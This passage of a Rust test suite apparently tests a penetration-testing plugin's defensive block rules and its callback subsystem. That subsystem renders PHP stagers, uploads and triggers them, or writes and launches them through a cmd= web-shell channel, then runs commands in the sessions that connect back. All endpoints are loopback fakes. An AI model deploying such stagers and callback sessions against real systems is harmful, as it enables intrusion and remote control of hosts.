        r#"{"action":"hook_set","paths":["hooked/gouchen_sentinel.php"],"mode":"block","rules":["path:/admin","param:eval("]}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["hooked"].as_array().unwrap().len(), 1, "{}", v);
    assert_eq!(v["hooked"][0]["path"], sent_abs, "{}", v);
    assert_eq!(v["hooked"][0]["mode"], "block", "{}", v);
    assert_eq!(v["hooked"][0]["rules_count"], 2, "{}", v);
    assert_eq!(
        v["hooked"][0]["rules_version"].as_u64().unwrap(),
        ver_before + 1,
        "版本随发 +1: {}",
        v
    );
    let on_disk = std::fs::read_to_string(&sent_abs).unwrap();
    assert!(
        on_disk.contains("mode=block|rule=path:/admin|rule=param:eval("),
        "嵌入串按序重渲染: {on_disk}"
    );

    // 不在册路径 = skipped（批处理语义——非硬错）。
    let r = call_defense(
        &st,
        r#"{"action":"hook_set","paths":["nowhere/nope.php"],"mode":"record"}"#,
    );
    assert!(!r.is_error, "批处理语义: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["skipped"].as_array().unwrap().len(), 1, "{}", v);
    assert!(
        v["skipped"][0]["reason"]
            .as_str()
            .unwrap()
            .contains("不在册"),
        "{}",
        v
    );

    // 事件视图：手工落事件档 JSONL（哨兵运行时形态）+ 一枚坏行 → 直读
    // （total 权威含坏行计数、items 注入 asset_id、新在前排序、limit 截窗）。
    std::fs::write(
        &events_abs,
        concat!(
            "{\"ts_ms\":100,\"ip\":\"10.0.0.1\",\"method\":\"GET\",\"path\":\"/admin\",\"rule_hit\":\"path:/admin\",\"action\":\"block\"}\n",
            "{\"ts_ms\":200,\"ip\":\"10.0.0.2\",\"method\":\"POST\",\"path\":\"/x\",\"rule_hit\":\"param:eval(\",\"action\":\"record\"}\n",
            "BROKEN-NOT-JSON\n",
        ),
    )
    .unwrap();
    let r = call_defense(
        &st,
        r#"{"action":"hook_events","paths":["hooked/gouchen_sentinel.php"],"limit":1}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"], 3, "三行全计（坏行算 broken 不算 items）: {}", v);
    assert_eq!(v["returned"], 1, "limit 截窗: {}", v);
    let items = v["items"].as_array().unwrap();
    assert_eq!(items[0]["ts_ms"], 200, "新在前: {}", v);
    assert_eq!(items[0]["asset_id"], v["sources"][0]["asset_id"], "{}", v);
    let src = &v["sources"].as_array().unwrap()[0];
    assert_eq!(src["lines"], 3, "{}", v);
    assert_eq!(src["broken"], 1, "{}", v);
    assert_eq!(src["capped"], false, "{}", v);

    // paths 缺席 = 全部台账行（同单行台账 → 同投影；坏行照常计数）。
    let r = call_defense(&st, r#"{"action":"hook_events"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"], 3, "{}", v);
    assert_eq!(v["sources"].as_array().unwrap().len(), 1, "{}", v);
}

// ---------------------------------------------------------------------------
// CS 回连臂全链（工具臂契约——监听启停/会话生命周期/急停闸/http-drop 与
// exec-drop 真流）。引擎纯函数与种子门禁归 engine/tests.rs，这层钉工具面
// 分发 + 引擎态真流（loopback 假执行件/假上传面/假执行通道）。
// ---------------------------------------------------------------------------

/// 拷真种子语言包到 env（CS 渲染/投放消费真模板——make_env 只建
/// profiles/rules，语言包按需补）。
fn copy_seed(env: &TestEnv, lang: &str) {
    let src = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("seeds/language")
        .join(lang)
        .join("cs.tmpl");
    let dst_dir = env.config_dir.join("language").join(lang);
    std::fs::create_dir_all(&dst_dir).unwrap();
    std::fs::copy(&src, dst_dir.join("cs.tmpl")).unwrap();
}

/// 拿一个空闲口（绑后即放——CS 监听要显式口，port 0 被拒）。
fn free_cs_port() -> u16 {
    std::net::TcpListener::bind("127.0.0.1:0")
        .unwrap()
        .local_addr()
        .unwrap()
        .port()
}

/// percent-decode（model::percent_encode 的逆——假端点解析 query 用）。
fn percent_decode(v: &str) -> String {
    let bytes = v.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            out.push(u8::from_str_radix(&v[i + 1..i + 3], 16).unwrap_or(b'%'));
            i += 3;
        } else {
            out.push(bytes[i]);
            i += 1;
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// 读齐「头 + Content-Length 声明体」的单请求（假端点共用读法——与
/// spawn_capture_endpoint 同纪律：单读+drop 会 RST 掐死响应）。无体声明
/// （GET/HEAD）= 头齐即齐。
fn read_one_request(sock: &mut std::net::TcpStream) -> String {
    use std::io::Read as _;
    let mut buf = Vec::new();
    let mut tmp = [0u8; 8192];
    loop {
        let complete = match buf.windows(4).position(|w| w == b"\r\n\r\n") {
            None => false,
            Some(h) => {
                let head = String::from_utf8_lossy(&buf[..h]).to_ascii_lowercase();
                match head
                    .lines()
                    .find_map(|l| l.strip_prefix("content-length:"))
                    .and_then(|v| v.trim().parse::<usize>().ok())
                {
                    Some(n) => buf.len() - h - 4 >= n,
                    None => true,
                }
            }
        };
        if complete {
            break;
        }
        let n = sock.read(&mut tmp).unwrap_or(0);
        if n == 0 {
            break;
        }
        buf.extend_from_slice(&tmp[..n]);
    }
    String::from_utf8_lossy(&buf).to_string()
}

fn reply_and_close(sock: &mut std::net::TcpStream, body: &str) {
    use std::io::Write as _;
    let resp = format!(
        "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let _ = sock.write_all(resp.as_bytes());
    let _ = sock.flush();
}

/// 假回连执行件（loopback GC1 对端）：发任意问候行 → 读命令行 → 回固定
/// 帧（`GC2 0 <len>` + `FAKE_EXEC_OK for [<cmd>]\n`）→ 对端断链即退。
/// 返回句柄（对端视角收到的命令行清单——协议下行面取证）。
fn spawn_fake_stager(port: u16, greeting: &str) -> std::thread::JoinHandle<Vec<String>> {
    let greeting = greeting.to_string();
    std::thread::spawn(move || {
        use std::io::{Read as _, Write as _};
        let mut sock =
            std::net::TcpStream::connect(("127.0.0.1", port)).expect("假执行件 connect 失败");
        sock.write_all(greeting.as_bytes()).unwrap();
        sock.write_all(b"\n").unwrap();
        sock.flush().unwrap();
        let mut cmds = Vec::new();
        let mut line = Vec::new();
        let mut buf = [0u8; 512];
        loop {
            let n = match sock.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => n,
            };
            line.extend_from_slice(&buf[..n]);
            while let Some(p) = line.iter().position(|&b| b == b'\n') {
                let l: Vec<u8> = line.drain(..=p).collect();
                let cmd = String::from_utf8_lossy(&l[..l.len() - 1])
                    .trim()
                    .to_string();
                if cmd.is_empty() {
                    continue;
                }
                cmds.push(cmd.clone());
                let body = format!("FAKE_EXEC_OK for [{cmd}]\n");
                sock.write_all(format!("GC2 0 {}\n", body.len()).as_bytes())
                    .unwrap();
                sock.write_all(body.as_bytes()).unwrap();
                sock.flush().unwrap();
            }
        }
        cmds
    })
}

/// http-drop 假上传面（两请求序）：POST multipart → 回
/// `saved: uploads/<名>` 回显（upload_code ≥400 = 拒收形态）；GET 触发 →
/// 固定确认体 GCOK。返回 (上传面 url, 请求原文清单句柄)。
fn spawn_cs_upload_endpoint(upload_code: u16) -> (String, std::thread::JoinHandle<Vec<String>>) {
    use std::io::Write as _;
    let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("loopback bind 失败");
    let addr = listener.local_addr().unwrap();
    let h = std::thread::spawn(move || {
        let mut raws = Vec::new();
        loop {
            let (mut sock, _) = match listener.accept() {
                Ok(x) => x,
                Err(_) => break,
            };
            let raw = read_one_request(&mut sock);
            let is_post = raw.starts_with("POST");
            let fname = raw
                .split("filename=\"")
                .nth(1)
                .and_then(|r| r.split('"').next())
                .unwrap_or("unnamed")
                .to_string();
            if !is_post {
                let _ = sock.write_all(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 4\r\nConnection: close\r\n\r\nGCOK".as_bytes(),
                );
                let _ = sock.flush();
                raws.push(raw);
                break; // 触发完成——两请求序收尾
            }
            if upload_code >= 400 {
                let _ = sock.write_all(
                    format!(
                        "HTTP/1.1 {upload_code} NOPE\r\nContent-Length: 6\r\nConnection: close\r\n\r\ndenied"
                    )
                    .as_bytes(),
                );
                let _ = sock.flush();
                raws.push(raw);
                break; // 拒收——引擎不触发，端点不再等第二个请求
            }
            let body = format!("saved: uploads/{fname}");
            reply_and_close(&mut sock, &body);
            raws.push(raw);
        }
        raws
    });
    (format!("http://{addr}/upload.php"), h)
}

/// exec-drop 假执行通道（预检/写入/探活/拉起四请求序，max_requests 钉
/// 收尾请求数——预检失败形态只来一问，端点不多等免 join 挂）：query 里的
/// cmd percent-decode 后按形态脚本应答——预检 `echo GCSH_OK`；写入回显
/// 携带的 b64 并记忆；探活回显记忆的 b64（读回比对真实闭环）；拉起回
/// launched。precheck_ok=false = 预检也回未命中（失败即停臂验证）。
fn spawn_cs_scripted_exec_endpoint(
    precheck_ok: bool,
    max_requests: usize,
) -> (String, std::thread::JoinHandle<Vec<String>>) {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("loopback bind 失败");
    let addr = listener.local_addr().unwrap();
    let h = std::thread::spawn(move || {
        let mut raws = Vec::new();
        let mut last_b64 = String::new();
        for _ in 0..max_requests {
            let (mut sock, _) = match listener.accept() {
                Ok(x) => x,
                Err(_) => break,
            };
            let raw = read_one_request(&mut sock);
            let q = raw
                .lines()
                .next()
                .unwrap_or("")
                .split(' ')
                .nth(1)
                .unwrap_or("")
                .to_string();
            let cmd = percent_decode(
                q.split('?')
                    .nth(1)
                    .unwrap_or("")
                    .split('&')
                    .find_map(|kv| kv.strip_prefix("cmd="))
                    .unwrap_or(""),
            );
            let out = if cmd.contains("echo GCSH_OK") {
                if precheck_ok {
                    "GCSH_OK".to_string()
                } else {
                    "not-found".to_string()
                }
            } else if let Some(rest) = cmd.split("printf %s '").nth(1) {
                last_b64 = rest.split('\'').next().unwrap_or("").to_string();
                last_b64.clone()
            } else if cmd.contains("|base64") {
                last_b64.clone()
            } else {
                "launched".to_string()
            };
            reply_and_close(&mut sock, &format!("OUT:{out}:END"));
            raws.push(raw);
        }
        raws
    });
    (format!("http://{addr}/exec.php"), h)
}

/// CS 八子动作端到端（工具臂契约 + 引擎态真流）：cs_listen port 0 拒 →
/// 启用（同步 tick serving 立即在位 + token 生成）→ status 投影 →
/// cs_render（缺模板诚实拒 → 拷真种子渲染三值 → 未知语言/坏 token 拒）→
/// cs_launch 门面（形态未定/互斥/不认识语言/模式不支持）→ 假执行件 ×2
/// 回连（cs_wait 后台落基线 → matched 先到先入册）→ cs_exec 点名不猜 +
/// 真帧往返 + 命令校验 → cs_kill 定点 + 唯一缺省 → token 失配静默拒
/// （reject_last 诊断）→ estop 四臂闸 + cs_kill 不受闸 + 解停复原 →
/// 停登解绑。
#[test]
fn cs_sessions_surface_dispatch_end_to_end() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = Arc::new(plugin_state(&env, Some(fake_llm_success), estop.clone()));
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("JSON 不可解: {e}"))
    };
    let err = |st: &PluginState, args: &str| -> String {
        let r = call_tool(st, args);
        assert!(r.is_error, "args={args} 应被拒绝: {}", r.content);
        r.content
    };

    // ---- cs_listen：port 0 拒 + 启用（同步 tick 在位）----
    let e = err(&st, r#"{"action":"cs_listen","enabled":true,"port":0}"#);
    assert!(e.contains("port 不能为 0"), "got: {e}");
    let e = err(&st, r#"{"action":"cs_listen"}"#);
    assert!(e.contains("缺少必填布尔参数: enabled"), "got: {e}");
    let port = free_cs_port();
    let v = ok(
        &st,
        &format!(r#"{{"action":"cs_listen","enabled":true,"port":{port}}}"#),
    );
    assert_eq!(v["enabled"], true);
    assert_eq!(v["serving"], true, "工具臂同步 tick——返回面带在位口: {v}");
    assert_eq!(v["actual_port"], port);
    let token = v["token"].as_str().expect("token 在场").to_string();
    assert!(
        (8..=64).contains(&token.chars().count()),
        "token 域: {token}"
    );

    // ---- cs_status 投影 ----
    let v = ok(&st, r#"{"action":"cs_status"}"#);
    assert_eq!(v["serving"], true);
    assert_eq!(v["configured_port"], port);
    assert_eq!(v["sessions"], 0);
    assert_eq!(v["accepted_total"], 0);
    assert_eq!(v["sessions_cap"], 16);
    assert!(v["protocol"].as_str().unwrap().contains("GC1"), "{v}");

    // ---- cs_render：缺模板诚实拒 → 拷种子后渲染三值 ----
    let e = err(
        &st,
        r#"{"action":"cs_render","lang":"php","callback_host":"127.0.0.1","callback_port":14444,"token":"tok-e2e-12345"}"#,
    );
    assert!(e.contains("模板缺席"), "got: {e}");
    copy_seed(&env, "php");
    let v = ok(
        &st,
        r#"{"action":"cs_render","lang":"php","callback_host":"127.0.0.1","callback_port":14444,"token":"tok-e2e-12345"}"#,
    );
    assert_eq!(v["ext"], ".php");
    let stager = v["stager"].as_str().unwrap();
    assert!(
        stager.contains("127.0.0.1")
            && stager.contains("14444")
            && stager.contains("tok-e2e-12345"),
        "渲染三值: {stager}"
    );
    assert!(!stager.contains("{callback_host}"), "无残留占位符");
    let e = err(
        &st,
        r#"{"action":"cs_render","lang":"go","callback_host":"127.0.0.1"}"#,
    );
    assert!(e.contains("无回连执行件投放形态"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"cs_render","lang":"php","callback_host":"127.0.0.1","token":"short"}"#,
    );
    assert!(e.contains("8..=64"), "got: {e}");

    // ---- cs_launch 门面（错误都在监听/网络面之前——这里只验拒绝文案）----
    let e = err(&st, r#"{"action":"cs_launch","lang":"php"}"#);
    assert!(e.contains("投放形态未定"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"cs_launch","lang":"php","url":"http://127.0.0.1/x","entry_id":"e1","path":"/tmp/gc.sh"}"#,
    );
    assert!(e.contains("互斥"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"cs_launch","lang":"go","url":"http://127.0.0.1/x"}"#,
    );
    assert!(e.contains("无回连执行件投放形态"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"cs_launch","lang":"jsp","entry_id":"e1","path":"/tmp/gc.jsp"}"#,
    );
    assert!(e.contains("不支持 exec-drop"), "got: {e}");

    // ---- 假执行件 ×2 回连：cs_wait 后台先落基线（只认基线之后的新会话）
    //      再连接——先到先入册 ----
    let waiter = {
        let st2 = Arc::clone(&st);
        std::thread::spawn(move || {
            let r = call_tool(
                &st2,
                r#"{"action":"cs_wait","timeout_secs":5,"expect_host":"127.0.0.1"}"#,
            );
            assert!(!r.is_error, "{}", r.content);
            serde_json::from_str::<serde_json::Value>(&r.content).unwrap()
        })
    };
    std::thread::sleep(Duration::from_millis(200)); // 等 cs_wait 落基线
    let s1 = spawn_fake_stager(port, &format!("GC1 {token} fake-linux@root"));
    // tool_tests 不跑 on_start（无后台 supervisor 线程）——轮询内同步补
    // tick 驱动 accept 泵（与 5370 行 estop 段同一 house pattern）。
    let s1_registered = wait_until(
        || {
            st.engine.cs_server_tick();
            ok(&st, r#"{"action":"cs_status"}"#)["accepted_total"]
                .as_u64()
                .unwrap()
                >= 1
        },
        Duration::from_secs(5),
    );
    assert!(
        s1_registered,
        "首个假执行件未入册: status={}",
        ok(&st, r#"{"action":"cs_status"}"#)
    );
    // 首件入册后才放第二件——入册序（seq）确定性，cs_wait 先到先入册。
    let s2 = spawn_fake_stager(port, &format!("GC1 {token} fake-win@admin"));
    assert!(
        wait_until(
            || {
                st.engine.cs_server_tick();
                ok(&st, r#"{"action":"cs_status"}"#)["accepted_total"]
                    .as_u64()
                    .unwrap()
                    >= 2
            },
            Duration::from_secs(5)
        ),
        "第二个假执行件未入册"
    );
    let v = waiter.join().unwrap();
    assert_eq!(v["matched"], true, "{}", v);
    assert_eq!(
        v["session"]["identity"], "fake-linux@root",
        "先到先入册: {}",
        v
    );
    assert_eq!(v["session"]["peer_ip"], "127.0.0.1");
    let cs_id0 = v["session"]["cs_id"].as_str().unwrap().to_string();
    let v = ok(&st, r#"{"action":"cs_list"}"#);
    assert_eq!(v["count"], 2, "{}", v);

    // ---- cs_exec：点名不猜 + 真帧往返 + 命令校验 ----
    let e = err(&st, r#"{"action":"cs_exec","cmd":"echo x"}"#);
    assert!(e.contains("点名"), "got: {e}");
    let e = err(&st, r#"{"action":"cs_kill"}"#);
    assert!(e.contains("点名"), "got: {e}");
    let v = ok(
        &st,
        &format!(r#"{{"action":"cs_exec","session_id":"{cs_id0}","cmd":"echo probe-one"}}"#),
    );
    assert_eq!(v["exit"], 0, "{}", v);
    assert!(
        v["output"].as_str().unwrap().contains("probe-one"),
        "GC2 帧回读: {}",
        v
    );
    assert_eq!(v["truncated"], false);
    // 会话内操作审计：cs.exec 事件入链（cs_id/cmd/exit——连接/断开/投放
    // 之外，单发命令也事后可重建）。
    let ev_path = crate::store::StorePaths::new(&env.data_dir).events_file();
    let exec_ev: Vec<serde_json::Value> = std::fs::read_to_string(&ev_path)
        .unwrap_or_default()
        .lines()
        .filter_map(|l| serde_json::from_str::<serde_json::Value>(l).ok())
        .filter(|v| v["type"] == "cs.exec")
        .collect();
    assert_eq!(exec_ev.len(), 1, "恰一条 cs.exec: {exec_ev:?}");
    assert_eq!(exec_ev[0]["payload"]["cs_id"], cs_id0.as_str());
    assert_eq!(exec_ev[0]["payload"]["identity"], "fake-linux@root");
    assert_eq!(exec_ev[0]["payload"]["cmd"], "echo probe-one");
    assert_eq!(exec_ev[0]["payload"]["exit"], 0);
    // 账本随行结果文本（CS_EXEC_OUTPUT_CAP 截帽——行动记录页内容面）。
    assert!(
        exec_ev[0]["payload"]["output"]
            .as_str()
            .unwrap_or("")
            .contains("probe-one"),
        "cs.exec 事件须随行结果文本: {}",
        exec_ev[0]
    );
    let e = err(
        &st,
        r#"{"action":"cs_exec","session_id":"nope","cmd":"echo x"}"#,
    );
    assert!(e.contains("会话不存在"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"cs_exec","session_id":"nope","cmd":"   "}"#,
    );
    assert!(e.contains("cmd 不能为空"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"cs_exec","session_id":"nope","cmd":"a\nb"}"#,
    );
    assert!(e.contains("不能含换行"), "got: {e}");
    let long_cmd = "x".repeat(513);
    let e = err(
        &st,
        &format!(r#"{{"action":"cs_exec","session_id":"nope","cmd":"{long_cmd}"}}"#),
    );
    assert!(e.contains("超帽"), "got: {e}");

    // ---- cs_kill：定点 + 唯一缺省 ----
    let v = ok(
        &st,
        &format!(r#"{{"action":"cs_kill","session_id":"{cs_id0}"}}"#),
    );
    assert_eq!(v["killed"], true, "{}", v);
    let v = ok(&st, r#"{"action":"cs_list"}"#);
    assert_eq!(v["count"], 1);
    let v = ok(&st, r#"{"action":"cs_kill"}"#);
    assert_eq!(v["killed"], true, "唯一会话缺省点名: {}", v);
    let v = ok(&st, r#"{"action":"cs_list"}"#);
    assert_eq!(v["count"], 0);
    let cmds1 = s1.join().unwrap();
    assert!(
        cmds1.iter().any(|c| c == "echo probe-one"),
        "假执行件下行面: {cmds1:?}"
    );
    let _ = s2.join().unwrap();

    // ---- token 失配：静默拒（不回话）+ 诊断面留痕 ----
    let v = ok(&st, r#"{"action":"cs_status"}"#);
    let rej0 = v["rejected_total"].as_u64().unwrap();
    let s3 = spawn_fake_stager(port, "GC1 wrong-token-999 intruder@x");
    assert!(
        wait_until(
            || {
                st.engine.cs_server_tick(); // accept 泵（无后台线程环境）
                let v = ok(&st, r#"{"action":"cs_status"}"#);
                v["rejected_total"].as_u64().unwrap() > rej0
            },
            Duration::from_secs(5)
        ),
        "失配连接未被拒（{rej0}）"
    );
    let v = ok(&st, r#"{"action":"cs_status"}"#);
    assert!(
        v["reject_last"]
            .as_str()
            .unwrap_or("")
            .contains("token-mismatch"),
        "诊断留痕: {}",
        v
    );
    assert_eq!(v["accepted_total"], 2, "失配不入册: {}", v);
    let _ = s3.join().unwrap();

    // ---- 急停：分发入口闸拦全部工具（含 cs_kill——「不受急停闸」是
    //      引擎内闸语义，工具面入口闸先拦）；解绑/复原走 engine 直调
    //      （绕过工具面入口闸验引擎态）。----
    estop.store(true, Ordering::SeqCst);
    let e = err(&st, r#"{"action":"cs_listen","enabled":true}"#);
    assert!(e.contains("急停冻结中"), "got: {e}");
    let e = err(&st, r#"{"action":"cs_wait","timeout_secs":1}"#);
    assert!(e.contains("急停冻结中"), "got: {e}");
    let e = err(&st, r#"{"action":"cs_exec","cmd":"echo x"}"#);
    assert!(e.contains("急停冻结中"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"cs_launch","lang":"php","url":"http://127.0.0.1/x"}"#,
    );
    assert!(e.contains("急停冻结中"), "got: {e}");
    let e = err(&st, r#"{"action":"cs_kill"}"#);
    assert!(e.contains("急停冻结中"), "入口闸罩 cs_kill: {e}");
    st.engine.cs_server_tick();
    let vs = st.engine.cs_status().unwrap();
    assert_eq!(vs["serving"], false, "estop 即刻解绑: {}", vs);
    assert_eq!(vs["enabled"], true, "欲态保持（release 复原）: {}", vs);
    estop.store(false, Ordering::SeqCst);
    st.engine.cs_server_tick();
    let vs = st.engine.cs_status().unwrap();
    assert_eq!(vs["serving"], true, "release 后复原: {}", vs);

    // ---- 停登解绑（会话保留语义——本测无会话，投影 enabled=false）----
    let v = ok(&st, r#"{"action":"cs_listen","enabled":false}"#);
    assert_eq!(v["enabled"], false);
    st.engine.cs_server_tick();
    let v = ok(&st, r#"{"action":"cs_status"}"#);
    assert_eq!(v["serving"], false);
    assert_eq!(v["enabled"], false);
}

/// kill 与在飞命令断裂竞态：同会话只发首个 CS_CLOSED（closed 幂等闸——
/// 否则审计面灌 killed+transport 双事件）。静默执行件（应答握手后不再
/// 应答命令）制造在飞窗口：exec 臂读帧悬挂 → kill 断链 → exec 臂断裂
/// 返回触发第二臂 cs_drop → 幂等闸短路。事件链该会话恰好一条 cs.closed。
#[test]
fn cs_kill_during_exec_race_single_closed_event() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = Arc::new(plugin_state(&env, Some(fake_llm_success), estop.clone()));
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("JSON 不可解: {e}"))
    };
    let port = free_cs_port();
    ok(
        &st,
        &format!(r#"{{"action":"cs_listen","enabled":true,"port":{port}}}"#),
    );
    let token = ok(&st, r#"{"action":"cs_status"}"#)["token"]
        .as_str()
        .expect("token 在场")
        .to_string();
    // 静默执行件：握手后只读不答（在飞命令读帧悬挂到断链）。
    let silent = {
        let token = token.clone();
        std::thread::spawn(move || {
            use std::io::{Read as _, Write as _};
            let mut sock =
                std::net::TcpStream::connect(("127.0.0.1", port)).expect("静默执行件 connect");
            sock.write_all(format!("GC1 {token} silent@proc\n").as_bytes())
                .expect("问候写入失败");
            sock.flush().expect("问候 flush 失败");
            let mut buf = [0u8; 64];
            loop {
                match sock.read(&mut buf) {
                    Ok(0) | Err(_) => break, // 断链退出（kill 后 read 返回）
                    Ok(_) => {}              // 收到命令不答——制造在飞窗口
                }
            }
        })
    };
    assert!(
        wait_until(
            || {
                st.engine.cs_server_tick(); // accept 泵（无后台线程环境）
                ok(&st, r#"{"action":"cs_status"}"#)["accepted_total"]
                    .as_u64()
                    .unwrap()
                    >= 1
            },
            Duration::from_secs(5)
        ),
        "静默执行件未入册"
    );
    let v = ok(&st, r#"{"action":"cs_list"}"#);
    let cs_id = v["sessions"][0]["cs_id"]
        .as_str()
        .expect("cs_id 在场")
        .to_string();
    // 在飞 exec：静默执行件不答，读帧悬挂（timeout 3 兜底）。
    let execer = {
        let st2 = Arc::clone(&st);
        let args = format!(
            r#"{{"action":"cs_exec","session_id":"{cs_id}","cmd":"echo hang","timeout_secs":3}}"#
        );
        std::thread::spawn(move || call_tool(&st2, &args))
    };
    // 在飞确认（io 锁被占 = busy——投影 try_lock 不阻塞）。
    assert!(
        wait_until(
            || {
                st.engine.cs_server_tick();
                ok(&st, r#"{"action":"cs_list"}"#)["sessions"][0]["busy"] == true
            },
            Duration::from_secs(3)
        ),
        "exec 未进在飞窗口（busy 未置位）"
    );
    // kill：投影 try_lock 不阻塞，shut 句柄立即断链——在飞臂当场断裂。
    let v = ok(
        &st,
        &format!(r#"{{"action":"cs_kill","session_id":"{cs_id}"}}"#),
    );
    assert_eq!(v["killed"], true, "{}", v);
    let r = execer.join().expect("exec 线程 panic");
    assert!(r.is_error, "断链后 exec 应断裂: {}", r.content);
    assert!(r.content.contains("传输断裂"), "got: {}", r.content);
    let _ = silent.join();
    // 收敛不变量：该会话事件链恰好一条 cs.closed（竞态第二臂被幂等闸
    // 短路）；reason 定为 killed（kill 臂先到——断链由它触发）。
    let ev_path = crate::store::StorePaths::new(&env.data_dir).events_file();
    let read_closed = || -> Vec<serde_json::Value> {
        std::fs::read_to_string(&ev_path)
            .unwrap_or_default()
            .lines()
            .filter_map(|l| serde_json::from_str::<serde_json::Value>(l).ok())
            .filter(|v| v["type"] == "cs.closed" && v["payload"]["cs_id"] == cs_id.as_str())
            .collect()
    };
    assert!(
        wait_until(
            || {
                let c = read_closed();
                c.len() == 1 && c[0]["payload"]["reason"] == "killed"
            },
            Duration::from_secs(5)
        ),
        "该会话 cs.closed 应恰一条且 reason=killed: {:?}",
        read_closed()
    );
}

/// cs_launch http-drop 真流（loopback 上传面）：multipart 投送渲染执行件
/// → 回显 saved: uploads/<名> → 触发地址按回显拼 → GET 回 GCOK →
/// trigger_source=echo + stager_ack；上传面 404 不触发（trigger skipped）。
#[test]
fn cs_launch_http_drop_end_to_end() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = Arc::new(plugin_state(&env, Some(fake_llm_success), estop.clone()));
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("JSON 不可解: {e}"))
    };
    copy_seed(&env, "php");

    let port = free_cs_port();
    let v = ok(
        &st,
        &format!(r#"{{"action":"cs_listen","enabled":true,"port":{port}}}"#),
    );
    let listen_port = v["actual_port"].as_u64().unwrap() as u16;
    let token = v["token"].as_str().unwrap().to_string();

    // echo 形态：回显带目录 → 触发地址按回显拼 + GCOK 确认。
    let (upload_url, srv) = spawn_cs_upload_endpoint(200);
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"cs_launch","lang":"php","url":"{upload_url}","callback_host":"127.0.0.1","callback_port":{listen_port},"filename":"gc_probe.php"}}"#
        ),
    );
    assert_eq!(v["mode"], "http-drop", "{}", v);
    assert_eq!(v["lang"], "php");
    assert_eq!(v["callback"], format!("127.0.0.1:{listen_port}"));
    assert_eq!(v["upload"]["code"], 200);
    assert_eq!(v["upload"]["field"], "f", "缺省字段名");
    assert_eq!(v["upload"]["filename"], "gc_probe.php");
    assert_eq!(v["trigger"]["source"], "echo", "{}", v);
    assert!(
        v["trigger"]["url"]
            .as_str()
            .unwrap()
            .ends_with("/uploads/gc_probe.php"),
        "{}",
        v
    );
    assert_eq!(v["trigger"]["result"]["stager_ack"], true, "{}", v);
    assert!(
        serde_json::to_string(&v["notes"])
            .unwrap()
            .contains("cs_wait"),
        "notes 指路 cs_wait: {}",
        v
    );
    let raws = srv.join().unwrap();
    assert_eq!(raws.len(), 2, "投送 + 触发两请求");
    assert!(
        raws[0].starts_with("POST"),
        "{}",
        raws[0].lines().next().unwrap_or("")
    );
    assert!(
        raws[0].contains(r#"name="f"; filename="gc_probe.php""#),
        "multipart 头: {}",
        raws[0]
    );
    assert!(
        raws[0].contains(&token) && raws[0].contains("GC1 "),
        "投送体是渲染后的执行件（token/GC1 在场）"
    );
    assert!(
        raws[1].starts_with("GET") && raws[1].contains("/uploads/gc_probe.php"),
        "触发请求: {}",
        raws[1].lines().next().unwrap_or("")
    );

    // 404 变体：上传面拒收 → 不触发（trigger skipped + notes 留痕）。
    let (url2, srv2) = spawn_cs_upload_endpoint(404);
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"cs_launch","lang":"php","url":"{url2}","callback_host":"127.0.0.1","callback_port":{listen_port},"filename":"gc_probe2.php"}}"#
        ),
    );
    assert_eq!(v["upload"]["code"], 404);
    assert_eq!(v["trigger"]["result"]["skipped"], true, "{}", v);
    assert_eq!(
        v["trigger"]["source"], "derived",
        "denied 体无回显路径——推导触发地址: {}",
        v
    );
    assert!(
        serde_json::to_string(&v["notes"])
            .unwrap()
            .contains("未触发"),
        "{}",
        v
    );
    let raws2 = srv2.join().unwrap();
    assert_eq!(raws2.len(), 1, "拒收不触发（单请求）");
}

/// cs_launch exec-drop 真流（loopback 假执行通道）：解释器预检（GCSH_OK）
/// → base64 写入 → 读回探活（回显写入的 b64——比对真实闭环）→ nohup 脱管
/// 拉起；预检失败 = 单请求即停（不写盘不拉起）；path 引号拒 + cmd 壳 Honest
/// 拒（bash 无 cmd 拉起形态）。
#[test]
fn cs_launch_exec_drop_end_to_end() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = Arc::new(plugin_state(&env, Some(fake_llm_success), estop.clone()));
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
